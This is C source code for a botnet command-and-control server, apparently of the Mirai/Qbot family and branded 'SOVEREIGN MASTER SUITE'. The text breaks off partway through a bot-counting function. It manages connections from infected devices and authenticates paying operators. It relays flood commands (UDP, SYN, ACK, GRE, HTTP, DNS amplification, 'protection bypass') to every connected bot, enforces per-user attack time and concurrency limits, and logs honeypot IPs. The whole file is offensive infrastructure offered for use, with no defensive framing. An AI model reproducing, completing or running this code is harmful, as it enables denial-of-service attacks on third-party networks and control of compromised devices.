#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <netdb.h>
#include <unistd.h>
#include <ctype.h>
#include <fcntl.h>
#include <errno.h>
#include <pthread.h>
#include <glob.h>
#include <signal.h>
#include <arpa/inet.h>
#include <sys/epoll.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/select.h>
#include <sys/time.h>
#include <linux/sysctl.h>

#define LOG_FORMAT      "(%s, %d, %s, %s, %s, %d, %s),\n"
#define USER_FORMAT     "\x1b[38;5;196m(\x1b[38;5;15m%s\x1b[38;5;196m, \x1b[38;5;15m%s\x1b[38;5;196m, \x1b[38;5;15m%s\x1b[38;5;196m, \x1b[38;5;15m%s\x1b[38;5;196m, \x1b[38;5;15m%s\x1b[38;5;196m, \x1b[38;5;15mAPI:%s\x1b[38;5;196m),\n"
#define MAXFDS          10000
#define EPOLL_TIMEOUT   -1
#define MAXCONCURRENT   10
#define MAXUSERS        30

#define USER_COMMANDS   13
#define ADMIN_COMMANDS  4

static volatile int epoll_fd = 0, attack_id = 0, listen_fd = 0, scanning = 1, attacking = 1, operatorCount = 0, last_attack = 0;
static uint32_t x, y, z, w;

#define MAX_GLOBAL_MISSIONS 1024
static time_t mission_expires[MAX_GLOBAL_MISSIONS];
static pthread_mutex_t mission_mutex = PTHREAD_MUTEX_INITIALIZER;

struct clientdata_t
{
    uint32_t ip;
    int fd, arch_len, scanning;
    char connected, arch[32];
} clients[MAXFDS];

struct accountinfo_t
{
    char username[100], password[100], floods[128], lastcmd[512], lastflood[256], *rdbuf; //128
    int fd, admin, maxbots;
    int attacktime, concurrents, running, time_logged, can_attack, connected, lastcmd_time, api_access;
    int ongoing_times[MAXCONCURRENT];
    int slotavail;
};

static struct accountinfo_t accinfo[MAXFDS];

#define MAX_ATTACKS 10

// Forward Declarations
void resolve_domain(int myfd, char *domain);
void pinger(int myfd, char *ip);
void deluser(int myfd, char *username);
void sendbanner(int myfd);
void botcount(int myfd, int dofind, char *findstr);
void userlist(int myfd);
void adduser(char *cmd);
void logcmd(int the_fd);

struct attack
{
  unsigned int attacknum;  
  unsigned char buf[256];
  unsigned char user_sent[100];
  unsigned int fd;
  int time_left;
};

struct attack attacks[MAX_ATTACKS];

int canprint = 0;
int globavail;

char *user_commands[USER_COMMANDS][2] = {
    {"\x1b[38;5;196m[\x1b[38;5;220mudpflood\x1b[38;5;196m]  \x1b[38;5;15m- \x1b[38;5;15mUDP-based Traffic Flood\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220msynflood\x1b[38;5;196m]  \x1b[38;5;15m- \x1b[38;5;15mTCP SYN Packet Flood\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mackflood\x1b[38;5;196m]  \x1b[38;5;15m- \x1b[38;5;15mTCP ACK Packet Flood\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mudpsmart\x1b[38;5;196m]  \x1b[38;5;15m- \x1b[38;5;15mSophisticated UDP Payload\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mtcpthread\x1b[38;5;196m] \x1b[38;5;15m- \x1b[38;5;15mHigh-Speed TCP Threads\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mtcpsocket\x1b[38;5;196m] \x1b[38;5;15m- \x1b[38;5;15mSocket-based L4 TCP\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mudpthread\x1b[38;5;196m] \x1b[38;5;15m- \x1b[38;5;15mThreaded UDP Attack\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mhttpflood\x1b[38;5;196m] \x1b[38;5;15m- \x1b[38;5;15mHTTP GET/POST Traffic\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mgreflood\x1b[38;5;196m]  \x1b[38;5;15m- \x1b[38;5;15mGRE Encapsulated Flood\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mdnsamp\x1b[38;5;196m]    \x1b[38;5;15m- \x1b[38;5;15mDNS Amplification\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mtcpstomp\x1b[38;5;196m]  \x1b[38;5;15m- \x1b[38;5;15mTCP Stomp Flood\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mudpbypass\x1b[38;5;196m] \x1b[38;5;15m- \x1b[38;5;15mUDP Protection Bypass\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220mtcpbypass\x1b[38;5;196m] \x1b[38;5;15m- \x1b[38;5;15mTCP Protection Bypass\r\n"}
};

char *admin_commands[ADMIN_COMMANDS][2] = {
    {"\x1b[38;5;196m[\x1b[38;5;220mfloods\x1b[38;5;196m]   \x1b[38;5;15m- \x1b[38;5;15mEnable/Disable Global Attacks\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220madduser\x1b[38;5;196m]   \x1b[38;5;15m- \x1b[38;5;15mRegister New Operator\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220musers\x1b[38;5;196m]     \x1b[38;5;15m- \x1b[38;5;15mManage Operator Accounts\r\n"},
    {"\x1b[38;5;196m[\x1b[38;5;220monline\x1b[38;5;196m]    \x1b[38;5;15m- \x1b[38;5;15mCurrent Session Monitor\r\n"},
};

int fdgets(unsigned char *buffer, int bufferSize, int fd, int mask)
{
    int total = 0, got = 0;
    unsigned char c;

    while (total < bufferSize - 1)
    {
        got = read(fd, &c, 1);
        if (got <= 0) return (total > 0) ? total : got;
        
        // Skip NULL bytes
        if (c == 0x00) continue;

        // Skip Telnet Negotiation Sequences (0xFF ...) - CMD + OPT
        if (c == 0xff) 
        {
            unsigned char opt[2];
            read(fd, opt, 2); 
            continue;
        }

        // Skip Terminal Control Sequences (\x1b...)
        if (c == 0x1b)
        {
            unsigned char next;
            if (read(fd, &next, 1) > 0)
            {
                if (next == '[') // CSI (Control Sequence Introducer)
                {
                    unsigned char junk;
                    while (read(fd, &junk, 1) > 0)
                    {
                        if ((junk >= '@' && junk <= '~')) // Final byte of CSI
                            break;
                    }
                }
                else if (next == ']') // OSC (Operating System Command)
                {
                    unsigned char junk;
                    while (read(fd, &junk, 1) > 0)
                    {
                        if (junk == 0x07 || junk == 0x1b) // BEL or ESC (Terminators)
                            break;
                    }
                    if (junk == 0x1b) read(fd, &junk, 1); // Consume the \ for ST
                }
                else if (next == '(' || next == ')') // G0/G1 charset sequences
                {
                    read(fd, &next, 1);
                }
            }
            continue;
        }

        if (c == '\n' || c == '\r') 
        {
            if (total > 0) break;
            continue; 
        }
        
        // Handle Backspace (ASCII 8 or 127)
        if (c == 8 || c == 127)
        {
            if (total > 0)
            {
                total--;
                write(fd, "\b \b", 3);
            }
            continue;
        }

        if (c >= 32 && c <= 126) // Printable characters
        {
            buffer[total++] = c;
            if (mask) 
                write(fd, "*", 1);
            else 
                write(fd, &c, 1);
        }
    }
    buffer[total] = '\0';
    write(fd, "\r\n", 2);
    return total;
}

void trim(char *str)
{
    int i, begin = 0, end = strlen(str) - 1;

    // Trim non-printable and whitespace from the beginning
    while (str[begin] != '\0' && (unsigned char)str[begin] <= 32)
        begin++;

    // Trim non-printable and whitespace from the end
    while (end >= begin && (unsigned char)str[end] <= 32)
        end--;

    for (i = begin; i <= end; i++)
        str[i - begin] = str[i];

    str[i - begin] = '\0';
}

int fd_set_blocking(int fd, int blocking)
{
    int flags = fcntl(fd, F_GETFL, 0);
    if (flags == -1)
        return 0;

    if (blocking)
        flags &= ~O_NONBLOCK;
    else
        flags |= O_NONBLOCK;

    return fcntl(fd, F_SETFL, flags) != -1;
}

int split(const char *txt, char delim, char ***tokens)
{
    int *tklen, *t, count = 1;
    char **arr, *p = (char *) txt;

    while (*p != '\0')
        if (*p++ == delim)
            count += 1;

    t = tklen = calloc (count, sizeof (int));
    for (p = (char *) txt; *p != '\0'; p++)
        *p == delim ? *t++ : (*t)++;

    *tokens = arr = malloc (count * sizeof (char *));
    t = tklen;
    p = *arr++ = calloc (*(t++) + 1, sizeof (char *));
    while (*txt != '\0')
    {
        if (*txt == delim)
        {
            p = *arr++ = calloc (*(t++) + 1, sizeof (char *));
            txt++;
        }
        else
            *p++ = *txt++;
    }

    free(tklen);
    return count;
}

char *read_line(int fd, char *buffer, int buffer_size)
{
    int p = 0, x = 0;

    memset(buffer, 0, buffer_size);
    while(1)
    {
        x = read(fd, buffer + p, 1);
        if (x < 0)
            break;
        if (buffer[p] == '\r' || buffer[p] == '\n')
            break;
        p++;
    }

    if (!x)
        return NULL;

    return buffer;
}

void clearnup_connection(struct clientdata_t *conn)
{
    if (conn->fd >= 1)
    {
        close(conn->fd);
        conn->fd = 0;
    }

    conn->connected = 0;
    conn->arch_len = 0;
    conn->scanning = 0;
    memset(conn->arch, 0, sizeof(conn->arch));
}

void terminate(void)
{
    int i;
    for (i = 0; i < MAXFDS; i++)
        clearnup_connection(&clients[i]);

    perror(NULL);
}

int broadcast_command(char *sendbuf, int maxcount, int maxtime, int myfd, char *floods, char *user, int admin_mode)
{
    if (attacking == 0)
    {
        write(myfd, "\x1b[38;5;231mfloods turn off by admin.\r\n", strlen("\x1b[38;5;231mfloods turn off by admin.\r\n"));
        return 0;
    }

    int currentrunning = 0;
    int i, f;

    for(i = 0; i < MAXFDS; i++)
    {
        if(accinfo[i].connected > 0)
        {
            for(f = 0; f < accinfo[i].concurrents; f++)
            {
                if(accinfo[i].ongoing_times[f] > 0)
                {
                    currentrunning++;
                }
            }
        }
    }

    if (currentrunning == MAX_ATTACKS)
    {
        char fbuf[128];
        sprintf(fbuf, "maximum global attacks running on cnc.\n");
        write(myfd, fbuf, strlen(fbuf));
        memset(fbuf, 0, sizeof(fbuf));
        return 0;
    }

    char tmpbuf[1024], snbuf[1024];
    strcpy(tmpbuf, sendbuf);

    int args_len, g_time, maxcnt = 0;
    char **arguments;

    if ((args_len = split(tmpbuf, ' ', &arguments)) <= 2)
    {
        for (i = 0; i < args_len; i++)
            free(arguments[i]);

        free(arguments);
        memset(tmpbuf, 0, sizeof(tmpbuf));
        write(myfd, "\x1b[38;5;231mformat: .[method] [target] [duration] [options]\r\n", strlen("\x1b[38;5;231mformat: .[method] [target] [duration] [options]\r\n"));
        return 0;
    }

    if (arguments[0][0] == '-')
    {
        int newmax = atoi(arguments[0] + 1);

        if ((newmax > maxcount || newmax < 1) && maxcount != -1)
        {
            for (i = 0; i < args_len; i++)
                free(arguments[i]);

            free(arguments);
            memset(tmpbuf, 0, sizeof(tmpbuf));
            write(myfd, "\x1b[38;5;231myou cannot use more bots.\r\n", strlen("\x1b[38;5;231myou cannot use more bots.\r\n"));
            return 0;
        }

        maxcnt = 1;
        maxcount = newmax;
        strcpy(snbuf, sendbuf + strlen(arguments[0]) + 1);
    }

    if (arguments[0 + maxcnt])
    {
        int args2_len, i, atk_found = 0;
        char **arguments2;

        if ((args2_len = split(floods, ',', &arguments2)) <= 0)
        {
            for (i = 0; i < args2_len; i++)
                free(arguments2[i]);

            free(arguments2);
            for (i = 0; i < args_len; i++)
                free(arguments[i]);

            memset(tmpbuf, 0, sizeof(tmpbuf));
            free(arguments);
            write(myfd, "\x1b[38;5;231merror, please contact admin.\r\n", strlen("\x1b[38;5;231merror, please contact admin.\r\n"));
            return 0;
        }

        if (args2_len == 1 && strcmp(arguments2[0], "all") == 0)
        {
            atk_found = 1;
            goto skip;
        }

        if (args2_len == 1 && strcmp(arguments2[0], "none") == 0)
        {
            atk_found = 0;
            goto skip;
        }

        for (i = 0; i < args2_len; i++)
        {
            int x;

            if (atk_found == 1)
                break;

            for (x = 0; x < USER_COMMANDS; x++)
            {
                if (strcmp(user_commands[x][0], arguments2[i]) == 0 && strcmp(arguments[0 + maxcnt], arguments2[i]) == 0)
                {
                    atk_found = 1;
                    break;
                }
            }
        }

        skip:
        if (atk_found == 0)
        {
            for (i = 0; i < args2_len; i++)
                free(arguments2[i]);

            free(arguments2);
            for (i = 0; i < args_len; i++)
                free(arguments[i]);

            memset(tmpbuf, 0, sizeof(tmpbuf));
            free(arguments);
            write(myfd, "\x1b[38;5;231minvalid method.\r\n", strlen("\x1b[38;5;231minvalid method.\r\n"));
            return 0;
        }

        for (i = 0; i < args2_len; i++)
            free(arguments2[i]);

        free(arguments2);
    }

    if (arguments[2 + maxcnt])
    {
        int atk_time = atoi(arguments[2 + maxcnt]);
        g_time = atk_time;
        if (atk_time > maxtime || atk_time > 86400)
        {
            for (i = 0; i < args_len; i++)
                free(arguments[i]);

            memset(tmpbuf, 0, sizeof(tmpbuf));
            free(arguments);
            write(myfd, "\x1b[38;5;231mattack time exceeds your limit.\r\n", strlen("\x1b[38;5;231mattack time exceeds your limit.\r\n"));
            return 0;
        }
    }

    memset(tmpbuf, 0, sizeof(tmpbuf));

    int n = 0, sentto = 0, fd = 0, err = 0;
    char rdbuf[1024];
    uint16_t len;
    struct sockaddr_in sockaddr = {0};

    if ((fd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP)) == -1)
        return 0;

    sockaddr.sin_family = AF_INET;
    sockaddr.sin_port = htons(56412);
    sockaddr.sin_addr.s_addr = inet_addr("127.0.0.1");

    if (connect(fd, (struct sockaddr *)&sockaddr, sizeof (struct sockaddr_in)) == -1)
    {
        close(fd);
        write(myfd, "\x1b[38;5;231mfailed to build api.\r\n", strlen("\x1b[38;5;231mfailed to build api.\r\n"));
        return 0;
    }

    if (maxcnt == 1)
        send(fd, snbuf, strlen(snbuf), 0);
    else
        send(fd, sendbuf, strlen(sendbuf), 0);
    send(fd, "\n", 1, 0);

    n = recv(fd, &len, sizeof (len), MSG_NOSIGNAL | MSG_PEEK);
    if (n == -1)
    {
        close(fd);
        write(myfd, "\x1b[38;5;231mfailed to build api.\r\n", strlen("\x1b[38;5;231mfailed to build api.\r\n"));
        return 0;
    }

    if (len == 0)
    {
        close(fd);
        write(myfd, "\x1b[38;5;231mfailed to build api.\r\n", strlen("\x1b[38;5;231mfailed to build api.\r\n"));
        return 0;
    }

    len = ntohs(len);
    if (len > sizeof (rdbuf))
    {
        close(fd);
        write(myfd, "\x1b[38;5;231mfailed to build api.\r\n", strlen("\x1b[38;5;231mfailed to build api.\r\n"));
        return 0;
    }

    n = recv(fd, rdbuf, len, MSG_NOSIGNAL | MSG_PEEK);
    if (n == -1)
    {
        close(fd);
        write(myfd, "\x1b[38;5;231mfailed to build api.\r\n", strlen("\x1b[38;5;231mfailed to build api.\r\n"));
        return 0;
    }

    recv(fd, &len, sizeof (len), MSG_NOSIGNAL);
    len = ntohs(len);
    recv(fd, rdbuf, len, MSG_NOSIGNAL);

    for (i = 0; i < MAXFDS; i++)
    {
        if (clients[i].connected == 1 && (maxcount == -1 || sentto < maxcount))
        {
            send(clients[i].fd, rdbuf, len, MSG_NOSIGNAL);
            sentto++;
        }
    }

    char prompt[512];
    if (sentto == 100000)
    {
        sprintf(prompt, "\x1b[38;5;231mcannot start attack.\r\n");
        for (i = 0; i < args_len; i++)
            free(arguments[i]);

        free(arguments);
        write(myfd, prompt, strlen(prompt));
        memset(prompt, 0,  sizeof(prompt));
        return 0;
    }
    else
    {
        time_t current_time;
        struct tm *local_time;
        current_time = time(NULL);
        local_time = localtime(&current_time);
        char ts[128];
        strcpy(ts, asctime(local_time));
        trim(ts); ts[strcspn(ts, "\n")] = 0;
        sprintf(prompt, "\x1b[38;5;15mattack sent successfully to %d devices.\r\n", sentto);
        //sprintf(prompt, "\x1b[32mAttack sent!\r\n");
    }

    FILE *log_file;
    char log_buf[256];
    time_t current_time;
    struct tm *local_time;
    current_time = time(NULL);
    local_time = localtime(&current_time);
    char ts[128];
    strcpy(ts, asctime(local_time));
    trim(ts); ts[strcspn(ts, "\n")] = 0;
    snprintf(log_buf, sizeof(log_buf), LOG_FORMAT, ts, attack_id, user, arguments[0], arguments[1], maxcount, arguments[2]);

    if ((log_file = fopen("logs.txt", "a")) == NULL)
    {
        for (i = 0; i < args_len; i++)
            free(arguments[i]);

        free(arguments);
        write(myfd, prompt, strlen(prompt));
        memset(prompt, 0,  sizeof(prompt));
        return 1;
    }

    fputs(log_buf, log_file);
    fclose(log_file);
    attack_id++;

    for (i = 0; i < args_len; i++)
        free(arguments[i]);

    free(arguments);
    write(myfd, prompt, strlen(prompt));
    memset(prompt, 0,  sizeof(prompt));
    return g_time;
}

void *ping_pong(void *arg)
{
    int i = 0;

    while(1)
    {
        for (i = 0; i < MAXFDS; i++)
        {
            if (clients[i].connected == 1 && clients[i].fd >= 1)
                send(clients[i].fd, "\x33\x66\x99", 3, MSG_NOSIGNAL);
        }

        sleep(20);
    }
}

/*
void scanner_enable(void)
{
    int i = 0;

    for (i = 0; i < MAXFDS; i++)
    {
        if (clients[i].connected == 1 && clients[i].scanning == 0 && clients[i].fd >= 1)
        {
            clients[i].scanning = 1;
            send(clients[i].fd, "\x66\x33\x99", 3, MSG_NOSIGNAL);
        }
    }
}

void scanner_disable(void)
{
    int i = 0;

    for (i = 0; i < MAXFDS; i++)
    {
        if (clients[i].connected == 1 && clients[i].scanning == 1 && clients[i].fd >= 1)
        {
            clients[i].scanning = 0;
            send(clients[i].fd, "\x33\x99\x66", 3, MSG_NOSIGNAL);
        }
    }
}
*/

void update_binaries(void)
{
    int i;
    for (i = 0; i < MAXFDS; i++)
    {
        if (clients[i].connected == 1 && clients[i].scanning == 1 && clients[i].fd >= 1)
        {
            clients[i].scanning = 0;
            send(clients[i].fd, "\x33\x99\x66", 3, MSG_NOSIGNAL);
        }
    }
}


void sendheader(int myfd)
{
    char *h1 = "\x1b[1;38;5;196m  [ \x1b[38;5;15mSOVEREIGN MASTER SUITE \x1b[38;5;196m| \x1b[38;5;220mELITE EDITION v16.7 \x1b[38;5;196m]\r\n";
    char *h2 = "\x1b[1;38;5;15m  ---------------------------------------------------------\r\n";
    write(myfd, h1, strlen(h1));
    write(myfd, h2, strlen(h2));
}

void sendbanner(int myfd)
{
    write(myfd, "\033[2J\033[H", 7);
    sendheader(myfd);
    write(myfd, "\r\n", 2);
}
void *tab_title_admin(void *arg)
{
    int myfd = *((int *)arg);
    while (1)
    {
        int botcount = 0, attkcount = 0, i, f;
        char title[128];
        for (i = 0; i < MAXFDS; i++) { if (clients[i].connected == 1 && clients[i].arch_len >= 1) botcount++; }
        for (i = 0; i < MAXFDS; i++) { if (accinfo[i].connected > 0) { for(f = 0; f < accinfo[i].concurrents; f++) { if(accinfo[i].ongoing_times[f] > time(NULL)) attkcount++; } } }
        sprintf(title, "\033]0;%d devices | %d/%d running\007", botcount, attkcount, MAX_ATTACKS);
        if (send(myfd, title, strlen(title), MSG_NOSIGNAL) <= 0) break;
        sleep(2);
    }
    pthread_exit(0);
}

void *tab_title_user(void *arg)
{
    int myfd = *((int *)arg);
    while (1)
    {
        int botcount = 0, attkcount = 0, i, f;
        char title[128];
        for (i = 0; i < MAXFDS; i++) { if (clients[i].connected == 1 && clients[i].arch_len >= 1) botcount++; }
        for (i = 0; i < MAXFDS; i++) { if (accinfo[i].connected == 1) { for(f = 0; f < accinfo[i].concurrents; f++) { if(accinfo[i].ongoing_times[f] > time(NULL)) attkcount++; } } }
        sprintf(title, "\033]0;%d devices | %d/%d running\007", botcount, attkcount, MAX_ATTACKS);
        if (send(myfd, title, strlen(title), MSG_NOSIGNAL) <= 0) break;
        sleep(2);
    }
    pthread_exit(0);
}

int create_and_bind(char *port)
{

    struct addrinfo hints;
    struct addrinfo *result, *rp;
    int s, sfd;

    memset(&hints, 0, sizeof (struct addrinfo));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_flags = AI_PASSIVE;
    s = getaddrinfo(NULL, port, &hints, &result);

    if (s != 0)
        return -1;

    for (rp = result; rp != NULL; rp = rp->ai_next)
    {
        sfd = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol);
        if (sfd == -1)
            continue;

        int yes = 1;
        if (setsockopt(sfd, SOL_SOCKET, SO_REUSEADDR, &yes, sizeof(int)) == -1)
        {
            terminate();
        }

        s = bind(sfd, rp->ai_addr, rp->ai_addrlen);
        if (s == 0)
            break;

        close(sfd);
    }

    if (rp == NULL)
        return -1;
    else
    {
        freeaddrinfo(result);
        return sfd;
    }
}

void loghp(char *ip)
{
    FILE *logFile;
    logFile = fopen("honeypots.txt", "a");
    if (logFile == NULL) return;
    fprintf(logFile, "%s\n", ip);
    fclose(logFile);
}

void *bot_event(void *arg)
{
    struct epoll_event event;
    struct epoll_event *events;

    events = calloc(MAXFDS, sizeof event);

    while (1)
    {
        int n, i;
        n = epoll_wait(epoll_fd, events, MAXFDS, EPOLL_TIMEOUT);

        for (i = 0; i < n; i++)
        {
            if ((events[i].events & EPOLLERR) || (events[i].events & EPOLLHUP) || (!(events[i].events & EPOLLIN)))
            {
                printf("[VIET-NAM] Client \x1b[31mTerminated\x1b[37m %d.%d.%d.%d (bot id %s)\n", clients[events[i].data.fd].ip & 0xff, (clients[events[i].data.fd].ip >> 8) & 0xff, (clients[events[i].data.fd].ip >> 16) & 0xff, (clients[events[i].data.fd].ip >> 24) & 0xff, clients[events[i].data.fd].arch);
                clearnup_connection(&clients[events[i].data.fd]);
                continue;
            }
            else if (listen_fd == events[i].data.fd)
            {
                while (1)
                {
                    int accept_fd, s, ipIndex;
                    struct sockaddr in_addr;
                    socklen_t in_len = sizeof(in_addr);

                    if ((accept_fd = accept(listen_fd, &in_addr, &in_len)) == -1)
                    {
                        if ((errno == EAGAIN) || (errno == EWOULDBLOCK))
                            break;
                        else
                        {
                            //printf("[cnc] Client Disconnected due to bad Recv %d.%d.%d.%d (bot id %s)\n", clients[event.data.fd].ip & 0xff, (clients[event.data.fd].ip >> 8) & 0xff, (clients[event.data.fd].ip >> 16) & 0xff, (clients[event.data.fd].ip >> 24) & 0xff, clients[event.data.fd].arch);
                            terminate();
                        }
                    }

                    if ((s = fd_set_blocking(accept_fd, 0)) == -1)
                    {
                        close(accept_fd);
                        break;
                    }

                    event.data.fd = accept_fd;
                    event.events =  EPOLLIN | EPOLLET;

                    if ((s = epoll_ctl(epoll_fd, EPOLL_CTL_ADD, accept_fd, &event)) == -1)
                    {
                        terminate();
                        break;
                    }

                    clients[event.data.fd].fd = event.data.fd;
                    clients[event.data.fd].ip = ((struct sockaddr_in *)&in_addr)->sin_addr.s_addr;
                    for(ipIndex = 0; ipIndex < MAXFDS; ipIndex++) // check for duplicate clients by seeing if any have the same IP as the one connecting
                    {
                        if(!clients[ipIndex].connected || ipIndex == event.data.fd) 
                            continue;

                        if(clients[ipIndex].ip == clients[event.data.fd].ip)
                        {
                            printf("[VIET-NAM] Duplicate \x1b[31mDeleted \x1b[37m%d.%d.%d.%d (bot id %s)\n", clients[event.data.fd].ip & 0xff, (clients[event.data.fd].ip >> 8) & 0xff, (clients[event.data.fd].ip >> 16) & 0xff, (clients[event.data.fd].ip >> 24) & 0xff, clients[event.data.fd].arch);
                            close(event.data.fd);
                            break;
                        }
                    }
                    //clients[event.data.fd].connected = 1;
                    //clients[event.data.fd].scanning = 0;
                    //printf("[cnc] Client Accepted %d.%d.%d.%d (bot id %d)\n", clients[event.data.fd].ip & 0xff, (clients[event.data.fd].ip >> 8) & 0xff, (clients[event.data.fd].ip >> 16) & 0xff, (clients[event.data.fd].ip >> 24) & 0xff, event.data.fd);
                    send(clients[event.data.fd].fd, "\x33\x66\x99", 3, MSG_NOSIGNAL);
                }
                continue;
            }
            else
            {
                int end = 0, fd = events[i].data.fd;

                while (1)
                {
                    char buf[32];
                    int count;

                    while ((count = recv(fd, buf, sizeof(buf), MSG_NOSIGNAL)) > 0)
                    {
                        char *buf_ptr = buf;

                        if (*buf_ptr++ == '\x33' &&  *buf_ptr++ == '\x66' && *buf_ptr++ == '\x99')
                        {
                            char lel;
                            int res;
                            clients[events[i].data.fd].arch_len = *(uint8_t *)buf_ptr;
                            buf_ptr += sizeof(uint8_t);
                            memcpy(clients[events[i].data.fd].arch, buf_ptr, clients[events[i].data.fd].arch_len);
                            lel = clients[events[i].data.fd].arch[0];
                            res = isalnum(lel);
                            if(res == 0)
                            {
                                printf("[VIET-NAM] Client \x1b[31mDeclined\x1b[37m (no bot id) %d.%d.%d.%d\n", clients[events[i].data.fd].ip & 0xff, (clients[events[i].data.fd].ip >> 8) & 0xff, (clients[events[i].data.fd].ip >> 16) & 0xff, (clients[events[i].data.fd].ip >> 24) & 0xff);
                                clearnup_connection(&clients[events[i].data.fd]);
                                break;
                            }
                            /*
                            char check_ip[16];
                            sprintf(check_ip, "%d.%d.%d.%d\n", clients[events[i].data.fd].ip & 0xff, (clients[events[i].data.fd].ip >> 8) & 0xff, (clients[events[i].data.fd].ip >> 16) & 0xff, (clients[events[i].data.fd].ip >> 24) & 0xff);
                            if(hpcheck(check_ip) == 0)
                            {
                                printf("[cnc] Honeypot \x1b[31mDeclined\x1b[37m (Blacklist) %d.%d.%d.%d\n", clients[events[i].data.fd].ip & 0xff, (clients[events[i].data.fd].ip >> 8) & 0xff, (clients[events[i].data.fd].ip >> 16) & 0xff, (clients[events[i].data.fd].ip >> 24) & 0xff);
                                close(clients[events[i].data.fd].fd);
                                clearnup_connection(&clients[events[i].data.fd]);
                                break;
                            }
                            */
                            clients[events[i].data.fd].connected = 1;
                            printf("[VIET-NAM] Client \x1b[32mAccepted\x1b[37m %d.%d.%d.%d (bot id %s)\n", clients[events[i].data.fd].ip & 0xff, (clients[events[i].data.fd].ip >> 8) & 0xff, (clients[events[i].data.fd].ip >> 16) & 0xff, (clients[events[i].data.fd].ip >> 24) & 0xff, clients[events[i].data.fd].arch);
                        }
                    }

                    memset(buf, 0, sizeof(buf));

                    if (count == -1)
                    {
                        if (errno != EAGAIN)
                            clearnup_connection(&clients[events[i].data.fd]);

                        break;
                    }
                    else if (count == 0)
                    {
                        clearnup_connection(&clients[events[i].data.fd]);
                        break;
                    }
                }
            }
        }
    }
}

void userlist(int myfd)
{
    char rdbuf[1024];
    int file_fd;

    if ((file_fd = open("logins.txt", O_RDONLY)) == -1)
    {
        write(myfd, "\x1b[96mFailed to open logins.txt\r\n", strlen("\x1b[96mFailed to open logins.txt\r\n"));
        return;
    }

    while (memset(rdbuf, 0, sizeof(rdbuf)) && read_line(file_fd, rdbuf, sizeof(rdbuf)) != NULL)
    {
        int args_len, i;
        char **arguments;

        if (rdbuf[0] == '\r' || rdbuf[0] == '\n' || rdbuf[0] == '#')
            continue;

        if ((args_len = split(rdbuf, ' ', &arguments)) != 8)
        {
            for (i = 0; i < args_len; i++)
                free(arguments[i]);

            free(arguments);
            continue;
        }

        char send_buf[256];
        snprintf(send_buf, sizeof(send_buf), USER_FORMAT, arguments[0], arguments[2], arguments[3], arguments[4], arguments[5], arguments[7]);
        write(myfd, send_buf, strlen(send_buf));
        memset(send_buf, 0, sizeof(send_buf));

        for (i = 0; i < args_len; i++)
            free(arguments[i]);

        free(arguments);
    }
}

int verify_user(int myfd, char *usr, char *pass)
{
    char rdbuf[1024];
    int file_fd;

    if ((file_fd = open("logins.txt", O_RDONLY)) == -1)
    {
        write(myfd, "\x1b[96mFailed to open logins.txt\r\n", strlen("\x1b[96mFailed to open logins.txt\r\n"));
        return 1;
    }

    while (memset(rdbuf, 0, sizeof(rdbuf)) && read_line(file_fd, rdbuf, sizeof(rdbuf)) != NULL)
    {
        int args_len, i;
        char **arguments;

        if (rdbuf[0] == '\r' || rdbuf[0] == '\n' || rdbuf[0] == '#')
            continue;

        if ((args_len = split(rdbuf, ' ', &arguments)) != 8)
        {
            for (i = 0; i < args_len; i++)
                free(arguments[i]);

            free(arguments);
            continue;
        }

        if(strcmp(arguments[0], usr) == 0 && strcmp(arguments[1], pass) == 0)
        {
            for (i = 0; i < args_len; i++)
                free(arguments[i]);

            free(arguments);
            close(file_fd);
            return 0;
        }

        for (i = 0; i < args_len; i++)
            free(arguments[i]);

        free(arguments);
    }
    close(file_fd);
    return 1;
}

void botcount(int myfd, int dofind, char *findstr)
{
    struct bot_entry_t {
        int count;
        char arch[500];
    } bot_entry[300];

    int i = 0, q = 0, x = 0, first = 1;

    for (i = 0; i < 300; i++)
    {
        bot_entry[i].count = 0;
        memset(bot_entry[i].arch, 0, sizeof(bot_entry[i].arch));
    }

    for (i = 0; i < MAXFDS; i++)
    {
        if (clients[i].arch_len >= 1 && clients[i].connected == 1)
        {
            if (first == 1)
            {
                strcpy(bot_entry[q].arch, clients[i].arch);
                bot_entry[q].count++;
                first = 0;
                q++;
                continue;
            }
            else
            {
                int found = 0;

                for (x = 0; x < q; x++)
                {
                    if (strcmp(bot_entry[x].arch, clients[i].arch) == 0)
                    {
                        found = 1;
                        bot_entry[x].count++;
                        break;
                    }
                }

                if (found == 0)
                {
                    strcpy(bot_entry[q].arch, clients[i].arch);
                    bot_entry[q].count++;
                    q++;
                    continue;
                }
            }
        }
    }

    for (i = 0; i < q; i++)
    {
        char sndbuf[1024];
        if (dofind == 1)
        {
            if (strstr(bot_entry[i].arch, findstr) != NULL)
            {
                sprintf(sndbuf, "\x1b[38;5;231m[%s] %d\r\n", bot_entry[i].arch, bot_entry[i].count);
                write(myfd, sndbuf, strlen(sndbuf));
                memset(sndbuf, 0, sizeof(sndbuf));
            }
        }
        else if (dofind == 2)
        {
            if (strcmp(bot_entry[i].arch, findstr) == 0)
            {
                sprintf(sndbuf, "\x1b[38;5;231m[%s] %d\r\n", bot_entry[i].arch, bot_entry[i].count);
                write(myfd, sndbuf, strlen(sndbuf));
                memset(sndbuf, 0, sizeof(sndbuf));
            }
        }
        else
        {
            if (strcmp(bot_entry[i].arch, "h") == 0)
            {
                sprintf(sndbuf, "\x1b[38;5;231m[unknown] %d\r\n", bot_entry[i].count);
                write(myfd, sndbuf, strlen(sndbuf));
                memset(sndbuf, 0, sizeof(sndbuf));
            }
            else
            {
